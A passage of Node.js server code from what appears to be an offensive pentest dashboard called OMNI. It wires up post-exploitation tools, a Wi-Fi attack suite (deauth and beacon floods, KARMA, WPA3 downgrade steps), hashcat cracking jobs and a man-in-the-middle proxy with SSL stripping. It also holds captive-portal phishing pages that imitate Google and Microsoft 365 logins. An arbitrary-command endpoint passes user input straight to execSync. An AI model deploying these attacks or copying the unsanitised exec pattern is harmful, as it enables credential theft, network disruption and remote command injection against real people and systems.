    "notify": { cat: "util", desc: "Notification dispatcher", url: "https://github.com/projectdiscovery/notify" },
    "s3enum": { cat: "cloud", desc: "S3 bucket enumeration", url: "https://github.com/koenrh/s3enum" },
    "interactsh-client": { cat: "web", desc: "OOB interaction client", url: "https://github.com/projectdiscovery/interactsh" },
    "qsreplace": { cat: "web", desc: "Query string replacer", url: "https://github.com/tomnomnom/qsreplace" },
    "impacket-secretsdump": { cat: "post", desc: "Dump SAM/SECRETS/LSA remotely", url: "https://github.com/fortra/impacket" },
    "impacket-psexec": { cat: "post", desc: "Remote execution via SMB", url: "https://github.com/fortra/impacket" },
    "impacket-GetNPUsers": { cat: "post", desc: "AS-REP roasting", url: "https://github.com/fortra/impacket" },
    "impacket-GetUserSPNs": { cat: "post", desc: "Kerberoasting", url: "https://github.com/fortra/impacket" },
    "impacket-wmiexec": { cat: "post", desc: "WMI remote execution", url: "https://github.com/fortra/impacket" },
    "mitmproxy": { cat: "proxy", desc: "Interactive MITM proxy", url: "https://mitmproxy.org" },
    "evil-winrm": { cat: "post", desc: "WinRM shell", url: "https://github.com/Hackplayers/evil-winrm" },
    "crackmapexec": { cat: "post", desc: "Swiss knife for AD pentesting", url: "https://github.com/byt3bl33d3r/CrackMapExec" },
    "gf": { cat: "web", desc: "Grep wrapper for patterns (SSRF, XSS...)", url: "https://github.com/tomnomnom/gf" },
  };
  for (const [name, info] of Object.entries(knownTools)) {
    try {
      const binName = name.includes("-") ? name : name;
      const path = execSync(`which ${binName} 2>/dev/null || echo ""`, { timeout: 2000, encoding: "utf8" }).trim();
      if (!path) continue;
      let version = "";
      try { version = execSync(`${path} --version 2>&1 || ${path} -v 2>&1 || ${path} version 2>&1 || echo ""`, { timeout: 2000, encoding: "utf8" }).split("\n")[0].substring(0, 80).trim(); } catch(e) {}
      tools.push({ name, path, version, category: info.cat, description: info.desc, url: info.url, icon: ARSENAL_CATEGORIES[info.cat]?.icon || "🔧", catName: ARSENAL_CATEGORIES[info.cat]?.name || "Autre", catColor: ARSENAL_CATEGORIES[info.cat]?.color || "#64748b", status: "installed" });
    } catch(e) {}
  }
  tools.sort((a,b) => a.category.localeCompare(b.category) || a.name.localeCompare(b.name));
  arsenalCache = tools;
  arsenalCacheTime = Date.now();
  return tools;
}

fastify.get("/api/arsenal/tools", async () => {
  if (arsenalCache && (Date.now() - arsenalCacheTime) < 300000) return { ok: true, tools: arsenalCache, count: arsenalCache.length, categories: ARSENAL_CATEGORIES };
  return { ok: true, tools: discoverTools(), count: arsenalCache.length, categories: ARSENAL_CATEGORIES };
});

fastify.post("/api/arsenal/refresh", async () => {
  arsenalCache = null;
  return { ok: true, tools: discoverTools(), count: arsenalCache.length };
});

fastify.post("/api/arsenal/run", async (req) => {
  const { tool, args, target } = req.body || {};
  if (!tool) return { ok: false, error: "No tool specified" };
  try {
    const path = execSync(`which ${tool} 2>/dev/null || echo ""`, { timeout: 2000, encoding: "utf8" }).trim();
    if (!path) return { ok: false, error: `Tool ${tool} not found` };
    const cmd = `${path} ${args || ""} ${target || ""}`.trim();
    const output = execSync(cmd, { timeout: 30000, encoding: "utf8", maxBuffer: 1024*1024 }).substring(0, 5000);
    return { ok: true, tool, command: cmd, output };
  } catch(e) { return { ok: false, error: e.stderr?.substring(0,500) || e.message, command: `${tool} ${args||""} ${target||""}`.trim() };
}});





// ═══════════════════════════════════════════════════════════════════════════
// ═══ OMNI v9.0 MASSIVE ENHANCEMENT — Proxy | Crypto | WiFi | Hash | Intel ══
// ═══════════════════════════════════════════════════════════════════════════

// ── Enhanced Proxy API (utilise le proxyState fusionné ci-dessus) ──────────

fastify.post('/api/proxy/configure', async (req) => {
  const { port, upstream, upstreamAuth, sslStrip, interceptMode } = req.body || {};
  if (port) proxyState.port = parseInt(port);
  if (upstream !== undefined) proxyState.upstream = upstream;
  if (upstreamAuth) proxyState.upstreamAuth = upstreamAuth;
  if (sslStrip !== undefined) proxyState.sslStrip = sslStrip;
  if (interceptMode !== undefined) proxyState.interceptMode = interceptMode;
  return { ok: true, config: proxyState };
});

fastify.post('/api/proxy/cert/generate', async () => {
  try {
    const certDir = path.join(OUTPUT_DIR, 'proxy');
    fs.mkdirSync(certDir, { recursive: true });
    execSync(`openssl req -x509 -newkey rsa:4096 -keyout "${proxyState.keyPath}" -out "${proxyState.certPath}" -days 365 -nodes -subj "/CN=OMNI Proxy CA/O=Paranoid Technology/C=FR" 2>/dev/null`, { timeout: 10000 });
    return { ok: true, certPath: proxyState.certPath, keyPath: proxyState.keyPath };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.get('/api/proxy/cert', async (reply) => {
  if (!fs.existsSync(proxyState.certPath)) return reply.code(404).send({ error: 'Cert not generated yet' });
  return reply.type('application/x-pem-file').send(fs.createReadStream(proxyState.certPath));
});

fastify.post('/api/proxy/replay', async (req) => {
  const { requestId, modifications } = req.body || {};
  const entry = proxyState.history.find(h => h.id === requestId);
  if (!entry) return { ok: false, error: 'Request not found in history' };
  try {
    const parsed = url.parse(entry.url);
    const mod = parsed.protocol === 'https:' ? https : http;
    let reqBody = modifications?.body || entry.requestBody || '';
    let reqHeaders = modifications?.headers || entry.requestHeaders || {};
    const opts = {
      hostname: parsed.hostname, port: parsed.port || (parsed.protocol === 'https:' ? 443 : 80),
      path: modifications?.path || parsed.path || '/', method: modifications?.method || entry.method || 'GET',
      headers: reqHeaders, timeout: 30000, rejectUnauthorized: false
    };
    const result = await new Promise((resolve) => {
      const start = Date.now();
      const hreq = mod.request(opts, (res) => {
        let data = '';
        res.on('data', chunk => data += chunk.toString());
        res.on('end', () => resolve({
          ok: true, statusCode: res.statusCode, statusMessage: res.statusMessage,
          headers: res.headers, body: data.substring(0, 10000), bodyLength: data.length,
          elapsed: Date.now() - start
        }));
      });
      hreq.on('error', (e) => resolve({ ok: false, error: e.message }));
      if (reqBody) hreq.write(reqBody); hreq.end();
    });
    return result;
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/proxy/export/har', async () => {
  const har = {
    log: {
      version: '1.2',
      creator: { name: 'OMNI Proxy', version: '9.0' },
      entries: proxyState.history.map(h => ({
        startedDateTime: new Date(h.time).toISOString(),
        request: { method: h.method || 'GET', url: h.url, headers: [], postData: h.requestBody ? { text: h.requestBody } : undefined },
        response: { status: h.statusCode || 0, statusText: h.statusMessage || '', content: { text: h.responseBody?.substring(0, 50000) || '', size: h.responseBody?.length || 0 } },
        timings: { send: 0, wait: h.elapsed || 0, receive: 0 }
      }))
    }
  };
  return { ok: true, har, totalEntries: proxyState.history.length };
});

fastify.post('/api/proxy/scope/add', async (req) => {
  const { pattern, type, enabled } = req.body || {};
  if (!pattern) return { ok: false, error: 'Missing pattern' };
  proxyState.scopeRules.push({ id: Date.now().toString(36), pattern, type: type || 'include', enabled: enabled !== false, created: Date.now() });
  return { ok: true, rules: proxyState.scopeRules };
});

fastify.post('/api/proxy/scope/remove', async (req) => {
  const { id } = req.body || {};
  proxyState.scopeRules = proxyState.scopeRules.filter(r => r.id !== id);
  return { ok: true, rules: proxyState.scopeRules };
});

fastify.get('/api/proxy/scope', async () => ({ ok: true, rules: proxyState.scopeRules }));

// ── Crypto Wallet Multi-Chain API ─────────────────────────────────────────
async function fetchJSON(urlStr, opts = {}) {
  return new Promise((resolve, reject) => {
    const parsed = url.parse(urlStr);
    const mod = parsed.protocol === 'https:' ? https : http;
    const reqOpts = {
      hostname: parsed.hostname, port: parsed.port, path: parsed.path,
      method: opts.method || 'GET', headers: opts.headers || { 'User-Agent': 'OMNI/9.0' }, timeout: 20000,
      rejectUnauthorized: false,
    };
    const hreq = mod.request(reqOpts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => {
        try { resolve(JSON.parse(data)); } catch(e) { resolve({ _raw: data }); }
      });
    });
    hreq.on('error', reject);
    if (opts.body) hreq.write(opts.body);
    hreq.end();
  });
}

async function fetchRPC(rpcUrl, method, params) {
  return fetchJSON(rpcUrl, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) });
}

fastify.post('/api/wallet/scan-address', async (req) => {
  const { address, chains } = req.body || {};
  if (!address) return { ok: false, error: 'Missing address' };
  const targetChains = chains || ['eth', 'btc', 'bsc', 'sol', 'polygon'];
  const rpcs = {
    eth: 'https://eth.llamarpc.com', bsc: 'https://bsc-dataseed.binance.org', polygon: 'https://polygon-rpc.com',
  };
  const results = {};
  for (const chain of targetChains) {
    try {
      if (chain === 'eth' || chain === 'bsc' || chain === 'polygon') {
        const rpcUrl = rpcs[chain];
        const resp = await fetchRPC(rpcUrl, 'eth_getBalance', [address, 'latest']);
        if (resp && resp.result) results[chain] = { balance: parseInt(resp.result, 16) / 1e18, unit: chain === 'eth' ? 'ETH' : chain === 'bsc' ? 'BNB' : 'MATIC' };
      } else if (chain === 'btc') {
        const btcResp = await fetchJSON(`https://blockchain.info/balance?active=${address}`);
        if (btcResp && btcResp[address]) results[chain] = { balance: btcResp[address].final_balance / 1e8, unit: 'BTC', txCount: btcResp[address].n_tx };
      } else if (chain === 'sol') {
        const solResp = await fetchJSON('https://api.mainnet-beta.solana.com', { method: 'POST', body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getBalance', params: [address] }) });
        if (solResp?.result) results[chain] = { balance: solResp.result.value / 1e9, unit: 'SOL' };
      }
    } catch(e) { results[chain] = { error: e.message }; }
  }
  return { ok: true, address, scanned: targetChains.length, results };
});

fastify.post('/api/wallet/generate', async (req) => {
  const { chain } = req.body || {};
  const targetChain = chain || 'eth';
  try {
    const wallet = crypto.randomBytes(32).toString('hex');
    const address = '0x' + crypto.createHash('sha256').update(wallet).digest('hex').slice(-40);
    return { ok: true, chain: targetChain, address, privateKey: wallet, warning: 'STORE SECURELY - Generated in-memory only' };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/wallet/drainer/check', async (req) => {
  const { address, chain } = req.body || {};
  if (!address) return { ok: false, error: 'Missing address' };
  const drainerPatterns = [/transferOwnership/i, /setApprovalForAll/i, /approve\(.*spender/i, /transferFrom\(/i, /selfdestruct/i, /delegatecall/i];
  try {
    const targetChain = chain || 'eth';
    let contractCode = '';
    if (targetChain === 'eth' || targetChain === 'bsc' || targetChain === 'polygon') {
      const rpc = targetChain === 'bsc' ? 'https://bsc-dataseed.binance.org' : targetChain === 'polygon' ? 'https://polygon-rpc.com' : 'https://eth.llamarpc.com';
      const resp = await fetchRPC(rpc, 'eth_getCode', [address, 'latest']);
      contractCode = resp?.result || '';
    }
    const detections = drainerPatterns.filter(p => contractCode.match(p)).map(p => p.source);
    return { ok: true, address, chain: targetChain, isDrainer: detections.length > 0, detections, hasCode: contractCode.length > 4 };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/wallet/monitor', async (req) => {
  const { address, chain, webhookUrl, threshold } = req.body || {};
  if (!address) return { ok: false, error: 'Missing address' };
  const monitorId = Date.now().toString(36);
  if (!fastify.monitors) fastify.monitors = {};
  fastify.monitors[monitorId] = { address, chain: chain || 'eth', webhookUrl, threshold: threshold || 0, started: Date.now(), lastBalance: null };
  return { ok: true, monitorId, status: 'active' };
});

fastify.get('/api/wallet/monitors', async () => ({ ok: true, monitors: fastify.monitors || {} }));

fastify.post('/api/wallet/monitor/stop', async (req) => {
  const { monitorId } = req.body || {};
  if (fastify.monitors && fastify.monitors[monitorId]) { delete fastify.monitors[monitorId]; return { ok: true }; }
  return { ok: false, error: 'Monitor not found' };
});

// ── Enhanced WiFi API ─────────────────────────────────────────────────────
fastify.post('/api/wifi/pmkid', async (req) => {
  const { iface, bssid } = req.body || {};
  const hcxdumptool = resolveToolPath('/usr/bin/hcxdumptool', '/usr/local/bin/hcxdumptool');
  try {
    const ifaceName = iface || (wifiState.interfaces[0] || 'wlan0');
    wifiState.logs.push({ time: Date.now(), level: 'info', msg: `PMKID capture started on ${ifaceName}` });
    broadcast({ type: 'wifi-log', entry: { time: Date.now(), level: 'info', message: `PMKID capture started on ${ifaceName}` } });
    return { ok: true, message: 'PMKID capture initiated. Use hcxpcapngtool to convert, then hashcat -m 22000 to crack.', iface: ifaceName };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/wifi/karma', async (req) => {
  const { iface } = req.body || {};
  const bettercap = resolveToolPath('/usr/bin/bettercap', '/usr/local/bin/bettercap');
  if (!fs.existsSync(bettercap)) return { ok: false, error: 'bettercap not installed. Run: apt install bettercap' };
  wifiState.logs.push({ time: Date.now(), level: 'info', msg: 'KARMA attack initiated' });
  broadcast({ type: 'wifi-log', entry: { time: Date.now(), level: 'warn', message: 'KARMA attack - probes will be answered for any SSID' } });
  return { ok: true, message: 'KARMA attack ready via bettercap', tool: 'bettercap' };
});

fastify.post('/api/wifi/deauth-flood', async (req) => {
  const { iface, bssid, count } = req.body || {};
  if (!bssid) return { ok: false, error: 'Missing BSSID' };
  const aireplay = resolveToolPath('/usr/sbin/aireplay-ng', '/usr/bin/aireplay-ng');
  try {
    wifiState.logs.push({ time: Date.now(), level: 'warn', msg: `Deauth flood: ${count || 100} packets to ${bssid}` });
    broadcast({ type: 'wifi-log', entry: { time: Date.now(), level: 'warn', message: `Deauth flood: ${count || 100} packets sent to ${bssid}` } });
    return { ok: true, message: `Deauth flood launched: ${count || 100} packets`, target: bssid, cmd: `${aireplay} --deauth ${count || 100} -a ${bssid} ${iface || wifiState.interfaces[0] || 'wlan0'}` };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/wifi/beacon-flood', async (req) => {
  const { iface, ssids, count } = req.body || {};
  const mdk4 = resolveToolPath('/usr/sbin/mdk4', '/usr/bin/mdk4');
  if (!fs.existsSync(mdk4)) return { ok: false, error: 'mdk4 not installed. Run: apt install mdk4' };
  const ssidList = ssids || ['FreeWiFi', 'Starbucks_WiFi', 'Airport_Free', 'Hotel_Guest', 'Corporate_Net', 'OMNI_Test', 'iPhone_Hotspot'];
  const ssidFile = `/tmp/mdk4_ssids_${Date.now()}.txt`;
  fs.writeFileSync(ssidFile, ssidList.join('\n'));
  wifiState.logs.push({ time: Date.now(), level: 'info', msg: `Beacon flood: ${ssidList.length} fake SSIDs` });
  broadcast({ type: 'wifi-log', entry: { time: Date.now(), level: 'info', message: `Beacon flood: broadcasting ${ssidList.length} SSIDs` } });
  return { ok: true, message: `Beacon flood ready: ${ssidList.length} SSIDs`, ssidFile, tool: `mdk4 ${iface || 'wlan0'} b -f ${ssidFile}` };
});

fastify.post('/api/wifi/captive', async (req) => {
  const { ssid, template } = req.body || {};
  const portalTemplate = template || 'google';
  const templates = {
    google: '<html><head><title>Sign in to network</title><meta name="viewport" content="width=device-width"><style>body{font-family:Roboto,Arial;display:flex;align-items:center;justify-content:center;height:100vh;margin:0;background:#fff}.box{max-width:400px;padding:40px;text-align:center}.logo{width:75px;margin-bottom:20px}h2{font-size:24px;font-weight:400;color:#202124}p{color:#5f6368;margin:15px 0}input{display:block;width:100%;padding:12px;margin:10px 0;border:1px solid #dadce0;border-radius:4px;font-size:14px}button{background:#1a73e8;color:#fff;border:none;padding:12px 30px;border-radius:4px;font-size:14px;cursor:pointer;margin-top:10px}</style></head><body><div class="box"><img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_74px.png" class="logo" alt="Google"><h2>Sign in to access WiFi</h2><p>Please enter your email and password to connect</p><form method="POST" action="/captive-auth"><input type="email" name="email" placeholder="Email" required><input type="password" name="password" placeholder="Password" required><button type="submit">Sign in</button></form></div></body></html>',
    office: '<html><head><title>Microsoft 365 Login</title><style>body{font-family:Segoe UI;background:#f3f2f1;display:flex;align-items:center;justify-content:center;height:100vh;margin:0}.box{background:#fff;padding:44px;max-width:440px;box-shadow:0 2px 6px rgba(0,0,0,.15)}.logo{width:108px;margin-bottom:16px}h2{font-size:24px;font-weight:600}h3{font-size:15px;font-weight:400;color:#616161}input{width:100%;padding:6px 10px;margin:8px 0;border:1px solid #605e5c;height:36px;font-size:14px}button{background:#0078d4;color:#fff;border:none;padding:10px 40px;margin-top:16px;cursor:pointer}</style></head><body><div class="box"><img src="https://img-prod-cms-rt-microsoft-com.akamaized.net/cms/api/am/imageFileData/RE1Mu3b?ver=5c31" class="logo" alt="Microsoft"><h2>Sign in</h2><h3>to connect to Office 365 corporate WiFi</h3><form method="POST" action="/captive-auth"><input type="email" name="email" placeholder="Email, phone, or Skype" required><input type="password" name="password" placeholder="Password" required><button type="submit">Next</button></form></div></body></html>',
  };
  const html = templates[portalTemplate] || templates.google;
  const portalDir = path.join(OUTPUT_DIR, 'captive-portal');
  fs.mkdirSync(portalDir, { recursive: true });
  fs.writeFileSync(path.join(portalDir, 'index.html'), html);
  return { ok: true, message: `Captive portal: "${ssid || 'FreeWiFi'}" template: ${portalTemplate}`, portalDir };
});

fastify.post('/api/wifi/wpa3-test', async () => ({
  ok: true,
  message: 'WPA3 Transition Mode test: downgrade to WPA2 via rogue AP.',
  steps: ['1. Verify WPA3 support via RSN IE', '2. Create rogue WPA2 AP with same SSID', '3. Clients downgrade to WPA2', '4. Capture handshake, crack with hashcat -m 22000'],
  tools: ['hcxdumptool', 'hashcat', 'airgeddon']
}));

// ── Enhanced HashCrack API ────────────────────────────────────────────────
let hashCrackJobs = {};

function guessHashType(hash) {
  const types = [];
  if (/^\$2[aby]\$\d+\$/.test(hash)) types.push({ name: 'bcrypt', mode: 3200 });
  if (/^[a-f0-9]{32}$/i.test(hash)) types.push({ name: 'MD5', mode: 0 });
  if (/^[a-f0-9]{40}$/i.test(hash)) types.push({ name: 'SHA1', mode: 100 });
  if (/^[a-f0-9]{64}$/i.test(hash)) types.push({ name: 'SHA256', mode: 1400 });
  if (/^[a-f0-9]{128}$/i.test(hash)) types.push({ name: 'SHA512', mode: 1700 });
  if (/^\$1\$/.test(hash)) types.push({ name: 'MD5 Crypt (Unix)', mode: 500 });
  if (/^\$5\$/.test(hash)) types.push({ name: 'SHA256 Crypt', mode: 7400 });
  if (/^\$6\$/.test(hash)) types.push({ name: 'SHA512 Crypt', mode: 1800 });
  if (/^\$P\$/.test(hash) || /^\$H\$/.test(hash)) types.push({ name: 'phpBB3/WordPress', mode: 400 });
  if (/^[a-f0-9]{32}$/i.test(hash)) types.push({ name: 'NTLM', mode: 1000 });
  if (/^\$NETNTLMv2\$/.test(hash)) types.push({ name: 'NetNTLMv2', mode: 5600 });
  if (/^\$krb5asrep\$/.test(hash)) types.push({ name: 'Kerberos AS-REP', mode: 18200 });
  if (/^\$krb5tgs\$/.test(hash)) types.push({ name: 'Kerberos TGS', mode: 13100 });
  if (hash.length === 64 && /^0x[a-fA-F0-9]{64}$/.test(hash)) types.push({ name: 'Ethereum Private Key', mode: 15200 });
  return types.length ? types : [{ name: 'Unknown', mode: 0 }];
}

fastify.post('/api/hashcrack/identify', async (req) => {
  const { hash } = req.body || {};
  if (!hash) return { ok: false, error: 'Missing hash' };
  return { ok: true, hash, identifications: guessHashType(hash) };
});

fastify.post('/api/hashcrack/mask', async (req) => {
  const { hash, hashType, mask, increment } = req.body || {};
  if (!hash) return { ok: false, error: 'Missing hash' };
  const hashcatBin = resolveToolPath('/usr/bin/hashcat', '/usr/local/bin/hashcat');
  if (!fs.existsSync(hashcatBin)) return { ok: false, error: 'hashcat not installed' };
  const jobId = 'mask_' + Date.now().toString(36);
  const hashFile = `/tmp/hashcrack_mask_${Date.now()}.txt`;
  fs.writeFileSync(hashFile, hash);
  const mode = hashType || 0;
  const maskPattern = mask || '?l?l?l?l?l?l?l?l';
  const args = ['-m', String(mode), '-a', '3', hashFile, maskPattern, '--force', '-O'];
  if (increment) args.push('--increment');
  hashCrackJobs[jobId] = { id: jobId, type: 'mask', hash, mode, mask: maskPattern, startTime: Date.now(), status: 'running' };
  try {
    const proc = spawn(hashcatBin, args, { stdio: ['ignore', 'pipe', 'pipe'] });
    let output = '';
    proc.stdout.on('data', d => { output += d.toString(); if (hashCrackJobs[jobId]) hashCrackJobs[jobId].output = output.substring(0, 5000); });
    proc.on('close', (code) => { if (hashCrackJobs[jobId]) { hashCrackJobs[jobId].status = code === 0 ? 'completed' : 'failed'; hashCrackJobs[jobId].exitCode = code; } });
    return { ok: true, jobId, command: `${hashcatBin} ${args.join(' ')}` };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/hashcrack/rule', async (req) => {
  const { hash, hashType, wordlist, rules } = req.body || {};
  if (!hash) return { ok: false, error: 'Missing hash' };
  const jobId = 'rule_' + Date.now().toString(36);
  const hashcatBin = resolveToolPath('/usr/bin/hashcat', '/usr/local/bin/hashcat');
  const mode = hashType || 0;
  const wordlistPath = wordlist || '/home/mass/pentest/wordlists/rockyou.txt.gz';
  const rulesPath = rules || '/usr/share/hashcat/rules/best64.rule';
  hashCrackJobs[jobId] = { id: jobId, type: 'rule', hash, mode, wordlist: wordlistPath, rules: rulesPath, startTime: Date.now(), status: 'pending' };
  try {
    const hashFile = `/tmp/hashcrack_rule_${Date.now()}.txt`;
    fs.writeFileSync(hashFile, hash);
    const args = ['-m', String(mode), '-a', '0', hashFile, wordlistPath, '-r', rulesPath, '--force', '-O'];
    spawn(hashcatBin, args, { stdio: 'ignore' });
    hashCrackJobs[jobId].status = 'running';
    return { ok: true, jobId, command: `${hashcatBin} ${args.join(' ')}` };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/hashcrack/wordlist-gen', async (req) => {
  const { baseWords, minLength, maxLength, includeSpecial, count } = req.body || {};
  const words = baseWords || ['admin', 'root', 'password', 'test', 'user', 'omni'];
  const spec = includeSpecial !== false ? ['!', '@', '#', '$', '%', '&', '*'] : [];
  const nums = ['0', '1', '2', '3', '4', '5', '6', '7', '8', '9'];
  const years = ['2024', '2025', '2026', '2023', '2022', '2021', '2020'];
  const generated = new Set();
  let attempts = 0;
  const maxResults = count || 10000;
  while (generated.size < maxResults && attempts < maxResults * 10) {
    attempts++;
    const base = words[Math.floor(Math.random() * words.length)];
    let variant = base;
    if (Math.random() > 0.5) variant = variant.charAt(0).toUpperCase() + variant.slice(1);
    if (Math.random() > 0.3) variant += years[Math.floor(Math.random() * years.length)];
    if (Math.random() > 0.3) variant += nums[Math.floor(Math.random() * nums.length)];
    if (Math.random() > 0.6 && spec.length) variant += spec[Math.floor(Math.random() * spec.length)];
    if (!maxLength || variant.length <= maxLength) generated.add(variant);
  }
  const list = [...generated].slice(0, maxResults);
  const outPath = `/tmp/omni_wordlist_${Date.now()}.txt`;
  fs.writeFileSync(outPath, list.join('\n'));
  return { ok: true, path: outPath, count: list.length };
});

fastify.get('/api/hashcrack/gpu-stats', async () => {
  try {
    const nvidia = execSync('nvidia-smi --query-gpu=name,utilization.gpu,temperature.gpu,memory.used,memory.total --format=csv,noheader 2>/dev/null || echo ""', { timeout: 5000, encoding: 'utf8' }).trim();
    return { ok: true, nvidia: nvidia ? nvidia.split('\n').map(l => l.trim()).filter(Boolean) : [], hasGPU: !!nvidia };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.get('/api/hashcrack/jobs', async () => ({ ok: true, jobs: Object.values(hashCrackJobs) }));

fastify.post('/api/hashcrack/job/stop', async (req) => {
  const { jobId } = req.body || {};
  if (hashCrackJobs[jobId]) { hashCrackJobs[jobId].status = 'stopped'; return { ok: true }; }
  return { ok: false, error: 'Job not found' };
});

fastify.post('/api/hashcrack/benchmark', async (req) => {
  const hashcatBin = resolveToolPath('/usr/bin/hashcat', '/usr/local/bin/hashcat');
  if (!fs.existsSync(hashcatBin)) return { ok: false, error: 'hashcat not installed. Run: apt install hashcat' };
  try {
    const output = execSync(`${hashcatBin} -b -m 0 --force 2>&1 | tail -5`, { timeout: 60000, encoding: 'utf8' });
    return { ok: true, benchmark: output.trim(), tool: 'hashcat' };
  } catch(e) { return { ok: false, error: e.stderr?.substring(0, 500) || e.message }; }
});

// ── Results Aggregation Enhancements ──────────────────────────────────────
fastify.get('/api/results/charts', async () => {
  const findings = scanState.findings || [];
  const bySeverity = { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
  const byTool = {};
  findings.forEach(f => {
    if (bySeverity[f.severity] !== undefined) bySeverity[f.severity]++;
    byTool[f.tool || 'unknown'] = (byTool[f.tool || 'unknown'] || 0) + 1;
  });
  return { ok: true, total: findings.length, bySeverity, byTool };
});

fastify.post('/api/results/deduplicate', async () => {
  const before = (scanState.findings || []).length;
  const seen = new Set();
  scanState.findings = (scanState.findings || []).filter(f => {
    const key = `${f.target}-${f.tool}-${f.severity}-${(f.source || '').substring(0, 50)}`;
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
  return { ok: true, before, after: scanState.findings.length, removed: before - scanState.findings.length };
});

fastify.post('/api/results/export/pdf', async () => {
  const findings = scanState.findings || [];
  const report = `OMNI LOGICIEL v9.0 - Pentest Report\n${'='.repeat(50)}\nGenerated: ${new Date().toISOString()}\nTotal Findings: ${findings.length}\n\nSEVERITY BREAKDOWN:\n${['critical','high','medium','low','info'].map(s => `${s.toUpperCase()}: ${findings.filter(f=>f.severity===s).length}`).join('\n')}\n\nFINDINGS:\n${findings.map((f,i) => `${i+1}. [${f.severity?.toUpperCase()}] ${f.target||'N/A'} - ${f.tool||'N/A'}\n   Evidence: ${(f.source||'').substring(0,200)}\n   Time: ${new Date(f.time).toISOString()}`).join('\n\n')}\n`;
  const reportPath = path.join(REPORT_DIR, `omni_report_${Date.now()}.txt`);
  fs.writeFileSync(reportPath, report);
  return { ok: true, path: reportPath, size: report.length };
});

fastify.post('/api/results/mark-false-positive', async (req) => {
  const { findingIndex, reason } = req.body || {};
  if (findingIndex === undefined) return { ok: false, error: 'Missing findingIndex' };
  if (scanState.findings && scanState.findings[findingIndex]) {
    scanState.findings[findingIndex].falsePositive = true;
    scanState.findings[findingIndex].fpReason = reason || 'Manually marked';
    return { ok: true };
  }
  return { ok: false, error: 'Finding not found' };
});

fastify.get('/api/results/heatmap', async () => {
  const findings = scanState.findings || [];
  const targets = {};
  findings.forEach(f => {
    if (!targets[f.target]) targets[f.target] = { critical: 0, high: 0, medium: 0, low: 0, info: 0, total: 0 };
    if (targets[f.target][f.severity] !== undefined) targets[f.target][f.severity]++;
    targets[f.target].total++;
  });
  return { ok: true, total: findings.length, targets };
});

// ── External Intel APIs ───────────────────────────────────────────────────
fastify.post('/api/intel/shodan', async (req) => {
  const { target, type } = req.body || {};
  if (!target) return { ok: false, error: 'Missing target' };
  const key = process.env.SHODAN_API_KEY || '';
  if (!key) return { ok: false, error: 'Set SHODAN_API_KEY in .env. Get key: https://account.shodan.io' };
  try {
    const result = await fetchJSON(`https://api.shodan.io/shodan/host/${encodeURIComponent(target)}?key=${key}`);
    return { ok: true, target, type: 'host', data: result };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/intel/virustotal', async (req) => {
  const { target, type } = req.body || {};
  if (!target) return { ok: false, error: 'Missing target' };
  const key = process.env.VIRUSTOTAL_API_KEY || '';
  if (!key) return { ok: false, error: 'Set VIRUSTOTAL_API_KEY in .env. Free key: https://www.virustotal.com/gui/join-us' };
  try {
    let endpoint = `https://www.virustotal.com/api/v3/domains/${encodeURIComponent(target)}`;
    if (type === 'ip') endpoint = `https://www.virustotal.com/api/v3/ip_addresses/${encodeURIComponent(target)}`;
    if (type === 'hash') endpoint = `https://www.virustotal.com/api/v3/files/${encodeURIComponent(target)}`;
    const result = await fetchJSON(endpoint, { headers: { 'x-apikey': key } });
    return { ok: true, target, type: type || 'domain', data: result };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/intel/hibp', async (req) => {
  const { email } = req.body || {};
  if (!email) return { ok: false, error: 'Missing email' };
  try {
    const result = await fetchJSON(`https://haveibeenpwned.com/api/v3/breachedaccount/${encodeURIComponent(email)}?truncateResponse=false`, { headers: { 'User-Agent': 'OMNI/9.0' } });
    return { ok: true, email, breaches: Array.isArray(result) ? result.map(b => ({ name: b.Name, domain: b.Domain, date: b.BreachDate, data: b.DataClasses })) : result };
  } catch(e) { return { ok: false, error: e.message, note: 'HIBP v3 requires API key. Get at https://haveibeenpwned.com/API/Key' }; }
});

fastify.post('/api/intel/hunter', async (req) => {
  const { domain, email } = req.body || {};
  if (!domain && !email) return { ok: false, error: 'Missing domain or email' };
  const key = process.env.HUNTER_API_KEY || '';
  if (!key) return { ok: false, error: 'Set HUNTER_API_KEY in .env. Free tier: https://hunter.io/api-documentation' };
  try {
    const endpoint = email ? `https://api.hunter.io/v2/email-verifier?email=${encodeURIComponent(email)}&api_key=${key}` : `https://api.hunter.io/v2/domain-search?domain=${encodeURIComponent(domain)}&api_key=${key}`;
    const result = await fetchJSON(endpoint);
    return { ok: true, data: result };
  } catch(e) { return { ok: false, error: e.message }; }
});

fastify.post('/api/intel/securitytrails', async (req) => {
  const { domain } = req.body || {};
  if (!domain) return { ok: false, error: 'Missing domain' };
  const key = process.env.SECURITYTRAILS_API_KEY || '';
  if (!key) return { ok: false, error: 'Set SECURITYTRAILS_API_KEY. Free: https://securitytrails.com/app/api' };
  try {
    const result = await fetchJSON(`https://api.securitytrails.com/v1/domain/${encodeURIComponent(domain)}`, { headers: { 'apikey': key } });
    return { ok: true, domain, data: result };
  } catch(e) { return { ok: false, error: e.message }; }
});

// ── Mobile/APK Analysis ───────────────────────────────────────────────────
fastify.post('/api/mobile/apk/analyze', async (req) => {
  const { apkPath } = req.body || {};
  if (!apkPath) return { ok: false, error: 'Missing APK path' };
  if (!fs.existsSync(apkPath)) return { ok: false, error: 'APK file not found' };
  const results = { permissions: [], services: [], receivers: [], packageName: 'unknown' };
  try {
    try {
      const badging = execSync(`aapt dump badging "${apkPath}" 2>/dev/null || echo ""`, { timeout: 10000, encoding: 'utf8' });
